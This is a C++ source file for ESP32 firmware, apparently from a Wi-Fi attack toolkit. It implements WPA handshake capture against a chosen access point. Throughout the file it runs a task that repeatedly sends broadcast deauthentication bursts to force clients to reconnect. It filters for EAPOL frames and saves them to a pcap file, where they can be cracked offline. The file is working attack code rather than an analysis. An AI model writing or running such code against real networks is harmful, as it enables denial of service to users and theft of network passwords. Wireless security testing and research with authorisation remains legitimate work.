#include "wifi_hs.h"

#include <cstring>

#include "esp_log.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "sniffer.h"
#include "wifi_attack.h"

static const char *TAG = "hs";

static struct {
    bool running;
    bool auto_deauth;
    bool started_sniffer; /* we started the sniffer, so we stop it too */
    TaskHandle_t task;
    uint8_t bssid[6];
    uint8_t channel;
    char ssid[33];
    uint32_t eapol_base; /* EAPOL count at start, to report only new frames */
    uint32_t bursts;
} S;

/* Periodically knocks clients off the target so they re-associate and emit a fresh
   4-way handshake. Uses the co-op burst, which injects on the channel the sniffer is
   already monitoring without grabbing the radio away from it. */
static void hs_task(void *)
{
    const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    while (S.running) {
        if (S.auto_deauth) {
            wifi_attack_deauth_burst(S.bssid, bcast, 16);
            S.bursts++;
        }
        for (int i = 0; i < 40 && S.running; i++) vTaskDelay(pdMS_TO_TICKS(100)); /* ~4 s */
    }
    S.task = nullptr;
    vTaskDelete(nullptr);
}

bool wifi_hs_start(const uint8_t bssid[6], const char *ssid, uint8_t channel, bool auto_deauth)
{
    if (S.running) return false;
    if (wifi_attack_radio_busy()) return false; /* a raw-TX attack owns the radio */

    bool started_sniffer = false;
    if (sniffer_running() && sniffer_mode() != SNIFF_MODE_AIR) sniffer_stop();
    if (!sniffer_running()) {
        if (!sniffer_start(SNIFF_MODE_AIR)) return false;
        started_sniffer = true;
    }

    memset(&S, 0, sizeof(S));
    memcpy(S.bssid, bssid, 6);
    S.channel = channel;
    S.auto_deauth = auto_deauth;
    S.started_sniffer = started_sniffer;
    if (ssid) strlcpy(S.ssid, ssid, sizeof(S.ssid));

    sniffer_set_channel(channel);
    sniffer_set_filter(SF_EAPOL);

    sniff_stats_t st;
    sniffer_stats(&st);
    S.eapol_base = st.eapol;

    sniffer_pcap_start();

    S.running = true;
    if (xTaskCreatePinnedToCore(hs_task, "handshake", 3072, nullptr, 4, &S.task, 0) != pdPASS) {
        S.running = false;
        sniffer_pcap_stop();
        if (started_sniffer) sniffer_stop();
        return false;
    }
    ESP_LOGW(TAG, "handshake capture on ch %d%s", channel, auto_deauth ? " (auto-deauth)" : "");
    return true;
}

void wifi_hs_stop(void)
{
    if (!S.running) return;
    S.running = false;
    while (S.task) vTaskDelay(pdMS_TO_TICKS(10));
    sniffer_pcap_stop();
    if (S.started_sniffer) sniffer_stop();
    S.started_sniffer = false;
}

bool wifi_hs_running(void) { return S.running; }

void wifi_hs_status(wifi_hs_status_t *out)
{
    memset(out, 0, sizeof(*out));
    out->running = S.running;
    out->auto_deauth = S.auto_deauth;
    out->channel = S.channel;
    memcpy(out->bssid, S.bssid, 6);
    strlcpy(out->ssid, S.ssid, sizeof(out->ssid));
    out->bursts = S.bursts;

    sniff_stats_t st;
    sniffer_stats(&st);
    out->eapol = st.eapol >= S.eapol_base ? st.eapol - S.eapol_base : st.eapol;

    pcap_state_t ps;
    sniffer_pcap_state(&ps);
    out->pcap_bytes = ps.bytes;
    strlcpy(out->pcap_path, ps.path, sizeof(out->pcap_path));
}

void wifi_hs_init(void) {}
